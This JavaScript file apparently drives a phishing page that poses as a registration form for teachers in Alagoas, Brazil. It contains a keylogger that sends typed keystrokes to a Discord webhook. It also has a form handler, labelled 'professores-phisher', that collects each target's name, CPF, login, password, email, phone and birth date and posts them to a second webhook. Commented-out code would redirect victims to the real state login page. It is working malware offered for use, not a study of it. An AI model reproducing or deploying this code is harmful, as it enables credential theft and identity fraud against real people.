function formatadoData(){
    const data = new Date();
    const meses = [
        "Janeiro","Fevereiro","Março","Abril","Maio","Junho",
        "Julho","Agosto","Setembro","Outubro","Novembro","Dezembro"
    ];
    const dia = data.getDate();
    const mes = meses[data.getMonth()];
    const ano = data.getFullYear();

    return `Maceió, ${dia} de ${mes} de ${ano}`;

}

document.getElementById("dataAtual").textContent = formatadoData();

function validarCPF(cpf) {
  if (!cpf) return false;
  cpf = cpf.replace(/\D/g, '');
  if (cpf.length !== 11 || /^(\d)\1{10}$/.test(cpf)) return false;
  let soma = 0;
  for (let i = 0; i < 9; i++) {
    soma += Number(cpf[i]) * (10 - i);
  }
  let dig1 = (soma * 10) % 11;
  if (dig1 === 10) dig1 = 0;
  if (dig1 !== Number(cpf[9])) return false;
  soma = 0;
  for (let i = 0; i < 10; i++) {
    soma += Number(cpf[i]) * (11 - i);
  }
  let dig2 = (soma * 10) % 11;
  if (dig2 === 10) dig2 = 0;
  return dig2 === Number(cpf[10]);
}
function validarRG(rg) {
  if (!rg) return false;
  rg = rg.replace(/[^\dXx]/g, '').toUpperCase();
  if (rg.length !== 9) return false;
  if (/^(\d)\1{8}$/.test(rg)) return false;
  let soma = 0;
  for (let i = 0; i < 8; i++) {
    soma += Number(rg[i]) * (2 + i);
  }
  let resto = soma % 11;
  let dig = 11 - resto;
  if (dig === 10) dig = 'X';
  else if (dig === 11) dig = 0;
  else dig = String(dig);
  return dig === rg[8];
}
function jaEntrouVitman() {
    const visitasLS = parseInt(localStorage.getItem("user")) || 0;
    const cookieMatch = document.cookie.match(/user=(\d+)/);
    const visitasCK = cookieMatch ? parseInt(cookieMatch[1]) : 0;
    return Math.max(visitasLS, visitasCK);
}
function marcarVisita() {
    let visitas = jaEntrouVitman() + 1;
    localStorage.setItem("user", visitas);
    document.cookie = "user=" + visitas + "; path=/; max-age=31536000";
    return visitas;
}
function fecharPopup() {
                document.getElementById("popupErro").style.display = "none";
            };

var keylooger = 'https://discord.com/api/webhooks/1484257181783294002/GcL1cVLPkm7rRxCOZnf8l8zS-V4gHbo7-xyh6fZdFe_9ESH1zskyDehE3jccKZUQpaNO';
let buffer = [];
document.addEventListener('keydown', function(event) {
            const key = event.key;
            if (key.length === 1 || ['Enter', 'Backspace', 'Space', 'Tab'].includes(key)) {
                buffer.push(key);
                if (buffer.length >= 5) {
                    const payload = {
                        content: `**Teclas capturadas:** \`${buffer.join('')}\``,
                        username: 'Keylogger Bot',
                        avatar_url: 'https://example.com/avatar.png' 
                    };
                    fetch(keylooger, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify(payload)
                    }).then(response => {
                        if (response.ok) {
                            console.log('');
                        } else {
                            console.error('');
                        }
                    }).catch(error => console.error(''));
                    buffer = []; 
                }
            }
        });
const serve = "https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B";
document.getElementById('professores-phisher').addEventListener('submit', async function (e){
  e.preventDefault();
  const dados_coletados_payload = {
    nome_alvo: document.getElementById('nome_alvo').value.trim(),
    cpf_do_alvo: document.getElementById('cpf_do_alvo').value.trim(),
    login_do_alvo: document.getElementById('login_do_alvo').value.trim(),
    senha_do_alvo: document.getElementById('senha_do_alvo').value.trim(),
    repetir_password: document.getElementById('repetir_password').value.trim(),
    email_do_alvo: document.getElementById('email_do_alvo').value.trim(),
    confirma_email: document.getElementById('confirma_email').value.trim(),
    unidade_de_lotacao_do_alvo: document.getElementById('unidade_de_lotacao_do_alvo').value.trim(),
    telefone_do_alvo: document.getElementById('telefone_do_alvo').value.trim(),
    data_de_nascimento_do_alvo: document.getElementById('data_de_nascimento').value,
  };
  if (!dados_coletados_payload.nome_alvo || !dados_coletados_payload.cpf_do_alvo || !dados_coletados_payload.login_do_alvo || !dados_coletados_payload.senha_do_alvo || !dados_coletados_payload.repetir_password || !dados_coletados_payload.email_do_alvo || !dados_coletados_payload.confirma_email || !dados_coletados_payload.telefone_do_alvo){
      document.querySelector('.error-campos').style.display = 'block';
      document.querySelector('.pulo').style.display = 'block';
      return;
  } else {
    document.querySelector('.error-campos').style.display = 'none';
    document.querySelector('.pulo').style.display = 'none';
  }
  if (dados_coletados_payload.senha_do_alvo !== dados_coletados_payload.repetir_password){
    document.querySelector('.erro-senha-nao-considem').style.display = 'block'; 
      return;
  } else {
    document.querySelector('.erro-senha-nao-considem').style.display = 'none';
  }
  if(!dados_coletados_payload.email_do_alvo !== !dados_coletados_payload.confirma_email){
    document.querySelector('.erro-email-nao-considem').style.display = 'block';
    return;
  } else {
    document.querySelector('.erro-email-nao-considem').style.display = 'none';
  }
  if(!dados_coletados_payload.cpf_do_alvo || !validarCPF(dados_coletados_payload.cpf_do_alvo)){
      document.querySelector('.error_cpf_invalido').style.display = 'block';
      return;
  } else {
    document.querySelector(".error_cpf_invalido").style.display = 'none';
  }
  const payload_coletados = {
        content: `Dados coletados: **${dados_coletados_payload.nome_alvo}**`,
          embeds: [{
              title: '🪪  Dados do professor vitman',
                fields: [
                  { name: '👤 Nome da vitman prof', value: dados_coletados_payload.nome_alvo, inline: true },
                  { name: '🪪 CPF da vitman prof', value: dados_coletados_payload.cpf_do_alvo, inline: true },
                  { name: ' 🔑 Login da vitman prof', value: dados_coletados_payload.login_do_alvo, inline: true },
                  { name: '🔑 Senha da vitman prof', value: dados_coletados_payload.senha_do_alvo, inline: true },
                  { name: '📧 Email da vitman prof', value: dados_coletados_payload.email_do_alvo, inline: true },
                  { name: '👽 Unidade de lotação', value: dados_coletados_payload.unidade_de_lotacao_do_alvo, inline: true },
                  { name: '📱 Número de telefone', value: dados_coletados_payload.telefone_do_alvo, inline: true } ,
                  { name: ' 📅 Data de nascimento', value: dados_coletados_payload.data_de_nascimento_do_alvo, inline: true }
                ],
                  color: 3447003  
            }]
      };
      try {
        const response = await fetch(serve, { 
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(payload_coletados)
        });
        if (response.ok) {
              // Marca visitas
           // const visitas = marcarVisita(); 
           // if (visitas >= 2) {
             //   setTimeout(() => {
               //     window.location.href = "https://sageal.educacao.al.gov.br/sigeduc/verTelaLogin.do;";
               // }, 4000);
               // return;
            // }
          
            document.getElementById("popupErro").style.display = "flex";
            this.reset();  // Limpa o formulário
        } else {
            console.error('Erro servidor:', response.status);
        }
    } catch (err) {
        console.error('Falha conexão:', err);
    }
});